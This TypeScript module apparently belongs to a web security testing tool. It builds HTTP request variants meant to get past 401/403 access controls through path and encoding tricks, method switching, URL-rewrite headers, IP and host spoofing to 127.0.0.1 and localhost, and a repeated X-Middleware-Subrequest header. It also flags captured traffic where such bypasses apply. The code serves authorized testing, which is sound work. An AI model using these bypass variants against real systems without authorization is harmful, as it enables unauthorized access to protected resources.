import type { ComposeRequest, Transaction } from '../../model'
import {
    bypassVariants,
    type BypassVariant,
    pct,
    suffix,
    prefix,
    middle,
    withPath,
    withHeader
} from '../../bypass'

export type Bypass403Submodule =
    | 'security::bypass403.path'
    | 'security::bypass403.method'
    | 'security::bypass403.header'
    | 'security::bypass403.ip'
    | 'security::bypass403.host'
    | 'security::bypass403.encoding'
    | 'security::bypass403.case'
    | 'security::bypass403.original'

export const BYPASS403_SUBMODULES: Bypass403Submodule[] = [
    'security::bypass403.path',
    'security::bypass403.method',
    'security::bypass403.header',
    'security::bypass403.ip',
    'security::bypass403.host',
    'security::bypass403.encoding',
    'security::bypass403.case',
    'security::bypass403.original'
]

/** Categorized bypass403 variants by submodule. */
export function categorizedBypassVariants(
    request: ComposeRequest,
    module: 'security::bypass403' | Bypass403Submodule,
    enabledTests: Set<string>
): BypassVariant[] {
    const url = new URL(request.url)
    const path = url.pathname
    const trimmed = path !== '/' ? path.replace(/\/+$/, '') : path
    const lastSlash = trimmed.lastIndexOf('/')
    const last = trimmed.slice(lastSlash + 1)
    const parent = trimmed.slice(0, lastSlash) || ''
    const variants: BypassVariant[] = []
    const add = (label: string, next: ComposeRequest) => variants.push({ label, request: next })

    const isPath = module === 'security::bypass403' || module === 'security::bypass403.path'
    const isMethod = module === 'security::bypass403' || module === 'security::bypass403.method'
    const isHeader = module === 'security::bypass403' || module === 'security::bypass403.header'
    const isIp = module === 'security::bypass403' || module === 'security::bypass403.ip'
    const isHost = module === 'security::bypass403' || module === 'security::bypass403.host'
    const isEncoding = module === 'security::bypass403' || module === 'security::bypass403.encoding'
    const isCase = module === 'security::bypass403' || module === 'security::bypass403.case'
    const isOriginal = module === 'security::bypass403' || module === 'security::bypass403.original'

    if (isOriginal && enabledTests.has('security::bypass403.original')) add('original', request)
    if (isPath && enabledTests.has('security::bypass403.path')) {
        for (const tail of suffix)
            add(`suffix:${tail}`, withPath(request, (trimmed === '/' ? '' : trimmed) + tail))
        for (const head of prefix)
            add(`prefix:${head}`, withPath(request, head + (trimmed === '/' ? '' : trimmed)))
        for (const filler of middle) {
            add(`mid:${filler}`, withPath(request, `${parent}/${filler}${last}`))
            add(`mid:${filler}/`, withPath(request, `${trimmed}/${filler}`))
        }
    }
    if (isCase && enabledTests.has('security::bypass403.case')) {
        add('case:upper', withPath(request, path.toUpperCase()))
        add('case:lower', withPath(request, path.toLowerCase()))
        add('case:last', withPath(request, trimmed.slice(0, -1) + last.slice(-1).toUpperCase()))
    }
    if (isEncoding && enabledTests.has('security::bypass403.encoding') && last) {
        add(
            `encode:first:${pct(last[0])}`,
            withPath(request, `${parent}/${pct(last[0])}${last.slice(1)}`)
        )
        add(
            `encode:last:${pct(last.slice(-1))}`,
            withPath(request, `${parent}/${last.slice(0, -1)}${pct(last.slice(-1))}`)
        )
        add(
            `encode:double:${pct(last.slice(-1))}`,
            withPath(request, `${parent}/${last.slice(0, -1)}%25${pct(last.slice(-1)).slice(1)}`)
        )
    }
    if (isMethod && enabledTests.has('security::bypass403.method')) {
        const methods = ['GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'OPTIONS', 'TRACE', 'HEAD']
        for (const method of methods)
            if (method !== request.method) add(`method:${method}`, { ...request, method })
    }
    if (isHeader && enabledTests.has('security::bypass403.header')) {
        const urlHeaders = [
            'X-Original-URL',
            'X-Rewrite-URL',
            'X-Override-URL',
            'X-Forwarded-URI',
            'X-Forwarded-Path',
            'X-Original-URI'
        ]
        for (const name of urlHeaders) {
            add(`header:${name}`, withHeader(request, name, `${path}${url.search}`))
            add(`root:${name}`, withHeader(withPath(request, '/'), name, `${path}${url.search}`))
        }
    }
    if (isIp && enabledTests.has('security::bypass403.ip')) {
        const ipHeaders = [
            'X-Forwarded-For',
            'X-Real-IP',
            'X-Client-IP',
            'X-Originating-IP',
            'X-Remote-IP',
            'X-Remote-Addr',
            'CF-Connecting-IP',
            'True-Client-IP'
        ]
        for (const name of ipHeaders) add(`ip:${name}`, withHeader(request, name, '127.0.0.1'))
    }
    if (isHost && enabledTests.has('security::bypass403.host')) {
        for (const [name, value] of [
            ['X-Forwarded-Host', 'localhost'],
            ['X-Host', 'localhost'],
            ['Host', 'localhost'],
            ['X-Forwarded-Proto', 'https'],
            ['X-Forwarded-Scheme', 'https'],
            ['X-Forwarded-SSL', 'on'],
            ['Front-End-Https', 'on'],
            ['X-Url-Scheme', 'https'],
            ['X-Forwarded-Port', '443'],
            ['X-Port', '443'],
            ['Forwarded', 'for=127.0.0.1;proto=https;host=localhost'],
            ['X-Middleware-Subrequest', 'middleware:middleware:middleware:middleware:middleware']
        ] as const)
            add(`header:${name}`, withHeader(request, name, value))
    }

    // Deduplicate: several tricks can produce the same request.
    const seen = new Set<string>()
    return variants.filter(({ request: r }) => {
        const key = `${r.method} ${r.url} ${JSON.stringify(r.headers)} ${r.body}`
        if (seen.has(key)) return false
        seen.add(key)
        return true
    })
}

/** Detect which 401/403 bypass submodules apply to a captured transaction. */
export function detectBypass403Submodules(t: Transaction): string[] {
    const subs: string[] = []
    const all = { ...(t.requestHeaders ?? {}), ...(t.responseHeaders ?? {}) }
    const url = t.url?.toLowerCase() ?? ''
    const body = `${t.requestBody ?? ''}\n${t.responseBody ?? ''}`

    if (t.status !== 401 && t.status !== 403 && !/401|403/.test(body)) return subs

    if (/\.\.(\/|%2f|%5c|\\)/i.test(url)) subs.push('security::bypass403.path')
    if (
        /method=|_method|X-HTTP-Method-Override/i.test(url) ||
        /X-HTTP-Method-Override/i.test(Object.keys(all).join(','))
    )
        subs.push('security::bypass403.method')
    if (/x-forwarded-for|x-real-ip|x-originating-ip/i.test(Object.keys(all).join(',')))
        subs.push('security::bypass403.header')
    if (/x-forwarded-for/i.test(Object.keys(all).join(','))) subs.push('security::bypass403.ip')
    if (/host=|x-host|x-original-host/i.test(url)) subs.push('security::bypass403.host')
    if (/double.encoding|%252e|%u/i.test(url)) subs.push('security::bypass403.encoding')
    if (/[A-Z]/.test(url) && /admin/i.test(url)) subs.push('security::bypass403.case')
    if (/x-original-url|x-rewrite-url/i.test(Object.keys(all).join(',')))
        subs.push('security::bypass403.original')
    return subs
}
